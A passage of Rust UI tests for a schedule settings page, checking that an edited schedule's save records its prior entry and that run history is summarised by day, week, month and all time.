    click(cx, handle, "schedule-edit-nightly");
    type_schedule(cx, handle, &view, "when", "daily 05:00");
    drawn(cx, handle);
    assert_eq!(said(cx, &view).matches("    change: ").count(), 1, "{}", said(cx, &view));
    click(cx, handle, "schedule-form-save");
    // MENDED to the NEW fact, not loosened: a Save of a form that is open on an entry says which entry it stood on (`was`), so that the write can find out whether the file still says it.
    assert_eq!(
        *picked.borrow(),
        [Pick::UpdateScheduleFrom {
            name: "nightly".into(),
            was: ScheduleFields::of_entry(&meanwhile.schedules.list[0]),
            fields: ScheduleFields { name: "nightly".into(), when: "daily 05:00".into(), command: Some("make".into()), project: Some("~/app".into()), ..Default::default() },
        }]
    );
}

/// A run of `schedule` that started `ago` seconds before `now`, and ran for a minute.
fn made_at(id: u64, schedule: &str, now: i64, ago: i64, status: Status) -> Run {
    Run { id, schedule: schedule.to_string(), started: now - ago, finished: Some(now - ago + 60), status, why: "schedule".into(), seats: Vec::new(), note: None, read: false, finding: None, spent: None }
}

#[gpui_kit::test]
fn the_history_of_an_open_row_is_counted_over_the_period_that_is_chosen_from_the_runs_the_page_has_read(cx: &mut TestAppContext) {
    let (_guard, handle, view) = settings_window(cx, Page::Schedules, &a_schedule());
    let now = unix_now();
    let (hour, day) = (3600, 86_400);
    let history = vec![
        made_at(1, "nightly", now, 2 * hour, Status::Done),
        made_at(2, "nightly", now, 3 * day, Status::Done),
        made_at(3, "nightly", now, 3 * day + 600, Status::Failed),
        made_at(4, "nightly", now, 20 * day, Status::Done),
        made_at(5, "nightly", now, 60 * day, Status::Done),
        // Another Automation's runs are not this one's, and the same run written twice is one run.
        made_at(6, "other", now, hour, Status::Done),
        made_at(1, "nightly", now, 2 * hour, Status::Done),
    ];
    cx.update_window(handle, |_, _, cx| view.update(cx, |view, _| view.set_schedule_history(history.clone()))).expect("the window is open");
    drawn(cx, handle);
    click(cx, handle, "schedule-row-1");
    let shown = drawn(cx, handle);
    for period in Period::CHOICES {
        assert!(shown.has(&format!("schedule-period-{}-1", period.word())), "the choice {} is not drawn", period.word());
    }
    assert!(shown.has("schedule-summary-1"));
    // A week to begin with, and each choice is counted from the same history.
    let line = |period: Period| format!("    summary nightly: {} | {}\n", period.word(), summary_lines(&Summary::of(&history, "nightly", period, unix_now())).join(" | "));
    let told = said(cx, &view);
    assert!(told.contains(&line(Period::Week)), "{told}");
    let mut seen = Vec::new();
    for period in Period::CHOICES {
        click(cx, handle, &format!("schedule-period-{}-1", period.word()));
        drawn(cx, handle);
        let told = said(cx, &view);
        assert!(told.contains(&line(period)), "{}: {told}", period.word());
        seen.push(Summary::of(&history, "nightly", period, unix_now()).runs);
    }
    assert_eq!(seen, [1, 3, 4, 5], "the runs of the day, the week, the month and all of it, each counted once");
    let all = Summary::of(&history, "nightly", Period::All, unix_now());
    assert_eq!((all.said, all.failed.all()), (4, 1));
}
